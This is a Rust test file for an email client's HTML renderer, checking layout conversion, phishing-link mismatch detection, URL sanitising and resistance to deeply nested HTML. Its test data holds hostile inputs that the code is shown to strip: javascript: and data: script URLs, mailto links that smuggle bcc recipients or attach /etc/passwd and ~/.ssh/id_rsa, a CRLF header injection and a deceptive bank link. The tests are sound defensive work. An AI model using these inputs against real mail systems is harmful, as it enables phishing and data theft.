        assert_eq!(body.blocked_remote_images, 5);
        let p = parts(&body);
        assert_eq!(*p[0].1, para("Hi"));
        match p[1].1 {
            BodyBlock::Image(image) => {
                assert_eq!(image.alt, "Spring sale");
                assert_eq!(image.link.as_deref(), Some("https://shop.example/sale"));
                assert_eq!(image.width, Some(600));
                assert!(
                    matches!(&image.source, ImageSource::Remote { url } if url == "http://cdn.example/banner.png")
                );
            }
            other => panic!("{other:?}"),
        }
        assert!(
            matches!(p[2].1, BodyBlock::Image(i) if i.alt == "Company logo" && matches!(&i.source, ImageSource::Inline { content_id } if content_id == "logo123"))
        );
        assert!(
            matches!(p[3].1, BodyBlock::Image(i) if i.alt.is_empty() && matches!(&i.source, ImageSource::Inline { content_id } if content_id == "chart@x"))
        );
        // R6: a row of social icons is one line of links.
        let social = p[4].1.spans().unwrap();
        let texts: Vec<&str> = social.iter().map(|s| s.text.as_str()).collect();
        assert_eq!(texts, ["Facebook", " · ", "Instagram"], "{social:?}");
        assert_eq!(*p[5].1, para("Bye"));
        assert_eq!(p.len(), 6);
        assert!(
            !serde_json::to_string(&body)
                .unwrap()
                .contains("tracker.example")
        );
    }

    #[test]
    fn link_text_stays_clean_and_the_real_target_is_kept() {
        // R15: no " [url]" annotations in the spans; the reader draws a
        // warning badge from the label and the target. The plain-text form
        // (quotes, AI context) keeps the real target of a deceptive link.
        let body = html_to_blocks(
            r#"<p><a href="https://evil.example/login">https://www.mybank.com/login</a> and
               <a href="https://www.example.com/a">example.com</a> and
               <a href="https://ok.example/">Click here</a></p>"#,
        );
        let text = body.to_plain_text();
        assert_eq!(
            text,
            "https://www.mybank.com/login [https://evil.example/login] and example.com and Click here\n"
        );
        assert!(
            body.blocks[0]
                .spans()
                .unwrap()
                .iter()
                .all(|s| !s.text.contains('['))
        );
        assert_eq!(
            all_links(&body),
            vec![
                "https://evil.example/login".to_owned(),
                "https://www.example.com/a".to_owned(),
                "https://ok.example/".to_owned()
            ]
        );
        assert!(rumomail_core::links::link_mismatch(
            "https://www.mybank.com/login",
            "https://evil.example/login"
        ));
        // R14: adjacent links never touch and no underline covers a gap.
        let body = html_to_blocks(
            r#"<table><tr><td><a href="https://a.example/men">MEN</a></td><td><a href="https://a.example/women">WOMEN</a></td></tr></table><p><a href="https://x.example/1">one</a><a href="https://x.example/2">two</a></p>"#,
        );
        for block in &body.blocks {
            let spans = block.spans().unwrap();
            for pair in spans.windows(2) {
                assert!(
                    !(pair[0].link.is_some() && pair[1].link.is_some()),
                    "{spans:?}"
                );
            }
            for span in spans.iter().filter(|s| s.link.is_some()) {
                assert_eq!(span.text.trim(), span.text, "{span:?}");
            }
        }
        assert_eq!(body.to_plain_text(), "MEN · WOMEN\none two\n");
    }

    #[test]
    fn buttons_are_recognised_from_their_style() {
        let body = html_to_blocks(
            r##"<table><tr><td bgcolor="#111111" style="border-radius:24px;padding:12px 32px"><a href="https://t.example/track" style="color:#fff">Track package</a></td></tr></table>
            <p><a href="https://gh.example/run" style="background:#1f883d;color:#fff;border-radius:6px;padding:8px 16px;display:inline-block">View workflow run</a></p>
            <p><a href="https://ok.example/inline">an ordinary link</a> in a sentence.</p>"##,
        );
        let buttons: Vec<(&str, &str)> = body
            .blocks
            .iter()
            .filter_map(|b| match b.parts().1 {
                BodyBlock::Button { label, link } => Some((label.as_str(), link.as_str())),
                _ => None,
            })
            .collect();
        assert_eq!(
            buttons,
            [
                ("Track package", "https://t.example/track"),
                ("View workflow run", "https://gh.example/run")
            ]
        );
        assert!(
            body.to_plain_text()
                .contains("an ordinary link in a sentence.")
        );
    }

    #[test]
    fn inline_styles_that_carry_meaning_are_kept() {
        let body = html_to_blocks(
            r#"<div style="font-size:26px;font-weight:bold">Monthly statement</div>
            <p><span style="font-weight:700">Bold via style</span> and <span style="font-style:italic">italic</span>.</p>
            <p>Price: $19<sup>99</sup> /mo. Footnote<sup>1</sup>. H<sub>2</sub>O. Was <span style="text-decoration:line-through">$199.00</span> now $189<sup>99</sup>.</p>
            <div><span style="display:block">Order #A-1001</span><span style="display:block">Placed Dec 3</span></div>
            <div><a href="https://a.example/a" style="display:block">First</a><a href="https://a.example/b" style="display:block">Second</a></div>
            <div style="white-space:pre-wrap;font-family:monospace">Column A    Column B
apples      12</div>
            <p>Tracking: <span style="font-family:monospace">1Z 999</span></p>
            <p style="font-size:10px;color:#999">Fine print.</p>"#,
        );
        let p = parts(&body);
        assert!(
            matches!(p[0].1, BodyBlock::Heading { level: 1, .. }),
            "{:?}",
            p[0]
        );
        let spans = p[1].1.spans().unwrap();
        assert!(spans[0].bold && spans[0].text == "Bold via style");
        assert!(spans.iter().any(|s| s.italic && s.text == "italic"));
        let price = text_of(p[2].1);
        assert_eq!(
            price,
            "Price: $19.99 /mo. Footnote¹. H₂O. Was $199.00 now $189.99."
        );
        assert!(
            p[2].1
                .spans()
                .unwrap()
                .iter()
                .any(|s| s.strikethrough && s.text == "$199.00")
        );
        assert_eq!(text_of(p[3].1), "Order #A-1001");
        assert_eq!(text_of(p[4].1), "Placed Dec 3");
        assert_eq!(text_of(p[5].1), "First");
        assert_eq!(text_of(p[6].1), "Second");
        assert_eq!(
            *p[7].1,
            BodyBlock::Preformatted {
                text: "Column A    Column B\napples      12".into()
            }
        );
        assert!(
            p[8].1
                .spans()
                .unwrap()
                .iter()
                .any(|s| s.code && s.text == "1Z 999")
        );
        assert!(p[9].0.small && p[9].0.muted, "{:?}", p[9]);
    }

    #[test]
    fn list_items_with_several_paragraphs_do_not_repeat_their_marker() {
        let body = html_to_blocks(
            "<ul><li><p>a</p><p>b</p></li><li>c</li></ul><ol><li><p>First</p><p>still first</p></li><li>Second</li></ol>",
        );
        let p = parts(&body);
        assert_eq!(p.len(), 6, "{:#?}", body.blocks);
        assert!(
            matches!(p[0].1, BodyBlock::ListItem { ordinal: None, .. }) && !p[0].0.continuation
        );
        assert!(matches!(p[1].1, BodyBlock::ListItem { ordinal: None, .. }) && p[1].0.continuation);
        assert!(!p[2].0.continuation);
        assert!(matches!(
            p[3].1,
            BodyBlock::ListItem {
                ordinal: Some(1),
                ..
            }
        ));
        assert!(matches!(p[4].1, BodyBlock::ListItem { ordinal: None, .. }) && p[4].0.continuation);
        assert!(matches!(
            p[5].1,
            BodyBlock::ListItem {
                ordinal: Some(2),
                ..
            }
        ));
    }

    #[test]
    fn reply_history_folds_but_pull_quotes_and_quoted_lists_keep_their_kind() {
        // Apple Mail: attribution + blockquote type=cite with a list.
        let body = html_to_blocks(
            r#"<div>Perfect, thanks!</div><div><br></div><div>On Dec 16, 2026, at 18:40, Alex wrote:</div><blockquote type="cite"><div>Please bring:</div><ul><li>your laptop</li><li>a charger</li></ul></blockquote>"#,
        );
        let p = parts(&body);
        assert!(!p[0].0.history);
        assert!(p[1].0.history, "attribution: {:?}", p[1]);
        assert!(matches!(p[2], (a, BodyBlock::Quote { depth: 1, .. }) if a.history));
        assert!(matches!(p[3], (a, BodyBlock::ListItem { .. }) if a.history && a.quote_depth == 1));
        // Gmail's quote container.
        let body = html_to_blocks(
            r#"<div>Yes.</div><div class="gmail_quote"><div class="gmail_attr">On Mon, Ada wrote:<br></div><blockquote class="gmail_quote">old</blockquote></div>"#,
        );
        let p = parts(&body);
        assert!(!p[0].0.history && p[1..].iter().all(|(a, _)| a.history));
        // R16: Outlook's separator and fake bullets.
        let body = html_to_blocks(
            r#"<p class="MsoNormal">Approved.</p><p class="MsoListParagraph" style="margin-left:36pt;mso-list:l0 level1 lfo1"><![if !supportLists]><span style="font-family:Symbol">&middot;<span style="font:7.0pt 'Times New Roman'">&nbsp;&nbsp; </span></span><![endif]>Use the PO number</p><p class="MsoNormal"><span style="font-size:9.0pt;color:gray">Procurement Manager</span></p><div style="border:none;border-top:solid #E1E1E1 1.0pt;padding:3.0pt 0cm 0cm 0cm"><p><b>From:</b> Alex<br><b>Sent:</b> Wed<br><b>Subject:</b> Quote</p></div><p>Hi Henrik,</p>"#,
        );
        let p = parts(&body);
        assert!(matches!(p[1].1, BodyBlock::ListItem { .. }), "{:?}", p[1]);
        assert_eq!(text_of(p[1].1), "Use the PO number");
        assert!(p[2].0.small && p[2].0.muted && !p[2].0.history);
        assert!(p[3..].iter().all(|(a, _)| a.history), "{:#?}", body.blocks);
        // A newsletter's blockquote is a pull-quote, never folded.
        let body = html_to_blocks(
            "<p>Intro.</p><blockquote><p>one</p><p>two</p><p>three</p></blockquote><p>More.</p>",
        );
        assert!(
            parts(&body)[1..4]
                .iter()
                .all(|(a, _)| a.pull_quote && !a.history)
        );
    }

    #[test]
    fn data_tables_become_grids_and_layout_tables_flow() {
        let body = html_to_blocks(
            r#"<table border="1"><thead><tr><th>Date</th><th>Description</th><th align="right">Amount</th></tr></thead>
            <tbody><tr><td>Dec 01</td><td>Coffee — beans</td><td align="right">−€24.90</td></tr>
            <tr><td>Dec 03</td><td>Salary</td><td align="right">+€4,250.00</td></tr></tbody></table>
            <table width="600"><tr><td><img src="https://i.example/a.png" width="24" height="24" alt="&#10003;"><br>Ordered<br>Dec 15</td><td><img src="https://i.example/b.png" width="24" height="24" alt=""><br>Out for delivery</td></tr></table>
            <table><tr><td width="24"><img src="https://i.example/x.png" width="16" height="16" alt="failed"></td><td><a href="https://ci.example/job/1">test (macos-14)</a></td><td align="right">Failed in 4 minutes</td></tr></table>"#,
        );
        let p = parts(&body);
        match p[0].1 {
            BodyBlock::Table(table) => {
                assert_eq!(table.header.len(), 3);
                assert_eq!(table.header[2].spans[0].text, "Amount");
                assert_eq!(table.rows.len(), 2);
                assert_eq!(
                    table.align,
                    vec![CellAlign::Start, CellAlign::Start, CellAlign::End]
                );
            }
            other => panic!("{other:?}"),
        }
        // R4: each tracker step is its own block, not "Ordered Dec 15 Out
        // for delivery".
        assert_eq!(text_of(p[1].1), "✓ Ordered\nDec 15");
        assert_eq!(text_of(p[2].1), "Out for delivery");
        // R19: the status icon is a mark on its job's line.
        assert_eq!(
            text_of(p[3].1),
            "✕ failed · test (macos-14) · Failed in 4 minutes"
        );
        assert!(p[3].1.spans().unwrap()[0].bold);
    }

    #[test]
    fn table_caps_keep_the_work_linear() {
        let mut html = String::from("<table border=1>");
        for row in 0..(rumomail_core::TABLE_MAX_ROWS + 50) {
            html.push_str("<tr>");
            for col in 0..(rumomail_core::TABLE_MAX_COLUMNS + 4) {
                html.push_str(&format!(
                    "<td>r{row}c{col} {}</td>",
                    "x".repeat(if col == 0 { 900 } else { 3 })
                ));
            }
            html.push_str("</tr>");
        }
        html.push_str("</table>");
        let started = std::time::Instant::now();
        let body = html_to_blocks(&html);
        assert!(started.elapsed() < Duration::from_secs(4));
        // Too long a cell makes it layout: still bounded, still all text.
        let text = body.to_plain_text();
        assert!(text.contains("r0c0") && text.contains("r249c11"));
        // A data table over the caps is truncated and says so.
        let mut html = String::from("<table border=1>");
        for row in 0..(rumomail_core::TABLE_MAX_ROWS + 50) {
            html.push_str("<tr>");
            for col in 0..(rumomail_core::TABLE_MAX_COLUMNS + 4) {
                html.push_str(&format!("<td>{row}.{col}</td>"));
            }
            html.push_str("</tr>");
        }
        html.push_str("</table>");
        let body = html_to_blocks(&html);
        match body.blocks[0].parts().1 {
            BodyBlock::Table(table) => {
                assert!(table.truncated);
                assert_eq!(table.rows.len(), rumomail_core::TABLE_MAX_ROWS);
                assert!(
                    table
                        .rows
                        .iter()
                        .all(|r| r.len() <= rumomail_core::TABLE_MAX_COLUMNS)
                );
            }
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn forwarded_html_headers_become_cards_and_are_not_history() {
        let body = html_to_blocks(
            r#"<div dir="ltr">FYI<br><br><div class="gmail_quote"><div dir="ltr" class="gmail_attr">---------- Forwarded message ---------<br>From: <strong class="gmail_sendername">Jonas Weber</strong> <span>&lt;<a href="mailto:jonas@northwind.example">jonas@northwind.example</a>&gt;</span><br>Date: Tue, Dec 15, 2026<br>Subject: Offsite<br>To: Alex<br></div><br><br><div>Adding Alex.</div></div></div>"#,
        );
        let p = parts(&body);
        assert_eq!(text_of(p[0].1), "FYI");
        match p[1].1 {
            BodyBlock::Forwarded(header) => {
                assert_eq!(header.from, "Jonas Weber <jonas@northwind.example>");
                assert_eq!(header.date.as_deref(), Some("Tue, Dec 15, 2026"));
            }
            other => panic!("{other:?}"),
        }
        assert_eq!(text_of(p[2].1), "Adding Alex.");
        assert!(p.iter().all(|(a, _)| !a.history));
    }

    #[test]
    fn rtl_blocks_are_marked() {
        let body = html_to_blocks(r#"<div dir="rtl">مرحبا بكم</div><p>שלום עולם</p><p>Hello</p>"#);
        let p = parts(&body);
        assert!(p[0].0.rtl && p[1].0.rtl && !p[2].0.rtl);
        assert!(plain_to_blocks("שלום עולם").blocks[0].parts().0.rtl);
    }

    #[test]
    fn html_text_urls_are_linkified() {
        let body = html_to_blocks(
            "<p>Naked: https://example.com/a?b=1&amp;c=2 and northwind.example/x, not CHANGELOG.md</p>",
        );
        assert_eq!(
            all_links(&body),
            vec![
                "https://example.com/a?b=1&c=2".to_owned(),
                "https://northwind.example/x".to_owned()
            ]
        );
    }

    #[test]
    fn render_body_prefers_plain_and_falls_back_to_html() {
        let both = MessageBody {
            plain: Some("plain version".into()),
            html: Some("<p>html version</p>".into()),
        };
        // The plain form (quoting, AI context) still prefers text/plain.
        assert_eq!(render_body(&both).blocks, vec![para("plain version")]);
        // R1: the display form prefers the HTML part...
        let display = render_body_with(&both, &RenderOptions::default());
        assert_eq!(display.blocks, vec![para("html version")]);
        // ...unless the user prefers plain text,
        let options = RenderOptions { prefer_plain: true };
        assert_eq!(
            render_body_with(&both, &options).blocks,
            vec![para("plain version")]
        );
        // or the HTML is degenerate: no text, only images, or far less
        // than the plain part.
        let image_only = MessageBody {
            plain: Some("The real text of the message.".into()),
            html: Some(r#"<img src="https://x.example/a.png" alt="">"#.into()),
        };
        assert_eq!(
            render_body_with(&image_only, &RenderOptions::default()).to_plain_text(),
            "The real text of the message.\n"
        );
        let thin = MessageBody {
            plain: Some("word ".repeat(200)),
            html: Some("<p>Your client cannot show this.</p>".into()),
        };
        assert!(
            render_body_with(&thin, &RenderOptions::default())
                .to_plain_text()
                .starts_with("word word")
        );
        let deep = MessageBody {
            plain: Some("readable".into()),
            html: Some(format!("{}x", "<div>".repeat(5_000))),
        };
        assert_eq!(
            render_body_with(&deep, &RenderOptions::default()).to_plain_text(),
            "readable\n"
        );
        let html_only = MessageBody {
            plain: Some("  \n".into()),
            html: Some("<p>html <b>version</b></p>".into()),
        };
        assert_eq!(render_body(&html_only).to_plain_text(), "html version\n");
        assert_eq!(
            render_body_with(&html_only, &RenderOptions::default()).to_plain_text(),
            "html version\n"
        );
        assert_eq!(
            render_body(&MessageBody::default()),
            RenderedBody::default()
        );
        assert_eq!(
            render_body_with(&MessageBody::default(), &RenderOptions::default()),
            RenderedBody::default()
        );
    }

    #[test]
    fn url_sanitiser_allows_only_web_and_mail_links() {
        assert_eq!(
            sanitize_url(" https://example.com/a?b=c#d ").as_deref(),
            Some("https://example.com/a?b=c#d")
        );
        assert_eq!(
            sanitize_url("HTTP://Example.COM").as_deref(),
            Some("http://example.com/")
        );
        assert_eq!(
            sanitize_url("mailto:ada@example.com?subject=Hi").as_deref(),
            Some("mailto:ada@example.com?subject=Hi")
        );
        assert_eq!(
            sanitize_url("//cdn.example.com/x").as_deref(),
            Some("https://cdn.example.com/x")
        );
        // mailto links keep the recipient and the four harmless fields only.
        assert_eq!(
            sanitize_url("mailto:a@b.example?attach=/etc/passwd").as_deref(),
            Some("mailto:a@b.example")
        );
        assert_eq!(
            sanitize_url(
                "mailto:a@b.example?Subject=Hello%20there+1&bcc=spy@evil.example&body=line1%0Aline2\
                 &attachment=~/.ssh/id_rsa&cc=c@d.example&X-Header=1&from=ceo@corp.example"
            )
            .as_deref(),
            Some(
                "mailto:a@b.example?subject=Hello%20there%2B1&body=line1%0Aline2&cc=c%40d%2Eexample"
            )
        );
        // A line break smuggled into a header field drops that field.
        assert_eq!(
            sanitize_url(
                "mailto:a@b.example?subject=Hi%0D%0ABcc:%20spy@evil.example&cc=x@y.example"
            )
            .as_deref(),
            Some("mailto:a@b.example?cc=x%40y%2Eexample")
        );
        assert_eq!(
            sanitize_url("mailto:a@b.example,c@d.example").as_deref(),
            Some("mailto:a@b.example,c@d.example")
        );
        for bad in [
            "javascript:alert(1)",
            "JaVaScRiPt:alert(1)",
            "java\nscript:alert(1)",
            " \tjavascript:alert(1)",
            "data:text/html,<script>alert(1)</script>",
            "file:///etc/passwd",
            "vbscript:msgbox(1)",
            "ftp://example.com/x",
            "x-apple-data-detectors://0",
            "/relative/path",
            "#fragment",
            "",
            "https://",
        ] {
            assert_eq!(sanitize_url(bad), None, "{bad:?}");
        }
        assert_eq!(
            sanitize_url(&format!("https://e.com/{}", "a".repeat(3000))),
            None
        );
        // IDN hosts are shown in their real (punycode) form.
        assert_eq!(
            sanitize_url("https://аpple.com/").as_deref(),
            Some("https://xn--pple-43d.com/")
        );
    }

    #[test]
    fn pathological_documents_do_not_blow_up() {
        let deep = format!("{}deep text{}", "<div>".repeat(5000), "</div>".repeat(5000));
        let body = html_to_blocks(&deep);
        assert_eq!(body.to_plain_text().trim(), "deep text");

        let huge = format!("<p>start</p>{}", "<p>x</p>".repeat(400_000));
        assert!(huge.len() > MAX_INPUT_BYTES);
        let body = html_to_blocks(&huge);
        assert!(body.blocks.len() < 300_000);
        assert_eq!(body.blocks[0], para("start"));

        assert_eq!(html_to_blocks("").blocks, vec![]);
        assert_eq!(html_to_blocks("<<<>>><p").blocks.len(), 1);
        let unclosed = html_to_blocks("<b>bold <i>both <p>para</b> tail");
        assert!(unclosed.to_plain_text().contains("para"));
    }

    #[test]
    fn zero_width_padding_and_whitespace_are_normalised() {
        let body = html_to_blocks(
            "<p>  a\u{200B}b \n\t c&nbsp;&nbsp;d\u{FEFF}  </p><p>\u{200C}&nbsp;</p>",
        );
        assert_eq!(body.blocks, vec![para("ab c d")]);
    }

    /// Hostile nesting must cost time proportional to the input. Before the
    /// bounded parse these took 22 s (release) for one megabyte and did not
    /// finish in ten minutes in a debug build.
    #[test]
    fn deeply_nested_html_is_rendered_in_linear_time() {
        let cases: Vec<(&str, String)> = vec![
            (
                "nested divs",
                format!(
                    "{}one-time code 482913{}",
                    "<div>".repeat(200_000),
                    "</div>".repeat(200_000)
                ),
            ),
            (
                "unclosed formatting",
                format!(
                    "{}still readable",
                    "<b><i><u><a href=\"https://x.example/\">".repeat(40_000)
                ),
            ),
            (
                "nested tables",
                format!("{}cell text", "<table><tr><td>".repeat(100_000)),
            ),
            (
                "misnested formatting reopened in every paragraph",
                (0..40_000)
                    .map(|i| format!("<p><b id=x{i}><i id=y{i}>word{i} "))
                    .collect::<String>(),
            ),
            (
                "unclosed spans around blocks",
                format!("{}tail text", "<span><div>".repeat(150_000)),
            ),
            (
                "nested lists",
                format!("{}item", "<ul><li>".repeat(150_000)),
            ),
            (
                "nested blockquotes and fonts",
                format!("{}quoted", "<blockquote><font color=red>".repeat(60_000)),
            ),
        ];
        for (name, html) in cases {
            let started = std::time::Instant::now();
            let body = html_to_blocks(&html);
            let elapsed = started.elapsed();
            // Generous for a loaded debug build; the unbounded parser
            // needed minutes for each of these.
            assert!(
                elapsed < Duration::from_secs(4),
                "{name}: {} bytes took {elapsed:?}",
                html.len()
            );
            let text = plain_text(&body);
            let expected = match name {
                "nested divs" => "one-time code 482913",
                "unclosed formatting" => "still readable",
                "nested tables" => "cell text",
                "misnested formatting reopened in every paragraph" => "word7 ",
                "unclosed spans around blocks" => "tail text",
                "nested lists" => "item",
                _ => "quoted",
            };
            assert!(
                text.contains(expected.trim()),
                "{name}: text lost: {:?}",
                &text[..text.len().min(80)]
            );
            // The fallback yields text only: nothing clickable or stylable
            // that the tree walk did not vet.
            for link in all_links(&body) {
                assert!(
                    link.starts_with("https://") || link.starts_with("mailto:"),
                    "{link}"
                );
            }
        }
    }

    #[test]
    fn the_text_fallback_drops_markup_scripts_and_attribute_urls() {
        let deep = "<div>".repeat(2_000);
        let html = format!(
            "<html><head><title>T</title><style>p{{color:red}}</style></head><body>\
             <!-- a <b>comment</b> -->{deep}\
             <p>Hello&nbsp;&amp; welcome</p><script>alert('x < y')</script>\
             <SCRIPT>second()</ScRiPt>\
             <a href=\"javascript:alert(1)\">click</a> <a href=\"https://evil.example/login\">your bank</a>\
             <img src=\"https://track.example/p.gif\" alt=\"pixel\"><br>Visit https://ok.example/page now\
             <textarea>typed</textarea><td>cell one</td><td>cell two</td> 1 < 2\
             </body></html>"
        );
        let body = html_to_blocks(&html);
        let text = plain_text(&body);
        assert!(text.contains("Hello & welcome"), "{text}");
        assert!(text.contains("click") && text.contains("your bank"));
        assert!(text.contains("cell one") && text.contains("cell two"));
        assert!(text.contains("1 < 2"));
        for gone in [
            "alert",
            "second()",
            "color:red",
            "comment",
            "javascript",
            "evil.example",
            "track.example",
            "typed",
            "<",
            "href",
        ] {
            if gone == "<" {
                assert_eq!(text.matches('<').count(), 1, "{text}");
            } else {
                assert!(!text.contains(gone), "{gone} survived in {text}");
            }
        }
        // Only a URL written out in the text becomes a link.
        assert_eq!(all_links(&body), vec!["https://ok.example/page".to_owned()]);
        assert_eq!(body.blocked_remote_images, 0);
    }

    /// Ordinary mail must not be diverted to the fallback: a deep but
    /// realistic layout and a long flat document keep their structure.
    #[test]
    fn realistic_documents_still_get_the_full_renderer() {
        // 30 nested layout tables (120 elements deep) around a link.
        let nested = format!(
            "{}<a href=\"https://example.com/x\"><b>Open</b></a>{}",
            "<table><tbody><tr><td>".repeat(30),
            "</td></tr></tbody></table>".repeat(30)
        );
        let body = html_to_blocks(&nested);
        assert_eq!(all_links(&body), vec!["https://example.com/x".to_owned()]);

        // A long newsletter: many rows, unclosed <p> and <li>, sloppy <font>.
        let mut long = String::from("<html><body>");
        for i in 0..20_000 {
            long.push_str(&format!(
                "<p>Paragraph {i} with <a href=\"https://example.com/{i}\">link</a><ul><li>one<li><font size=2>two</ul>"
            ));
        }
        assert!(long.len() > 1_500_000);
        let body = html_to_blocks(&long);
        let links = all_links(&body);
        assert!(
            links.len() > 15_000,
            "structure kept: {} links",
            links.len()
        );
        assert!(
            body.blocks
                .iter()
                .any(|b| matches!(b, BodyBlock::ListItem { .. }))
        );

        // Multi-byte text across chunk boundaries is not corrupted.
        let unicode = format!("<p>{}</p>", "héllo wörld — 日本語 ".repeat(2_000));
        let text = plain_text(&html_to_blocks(&unicode));
        assert_eq!(text.matches("héllo wörld — 日本語").count(), 2_000);
        assert!(!text.contains('\u{FFFD}'));
    }
}
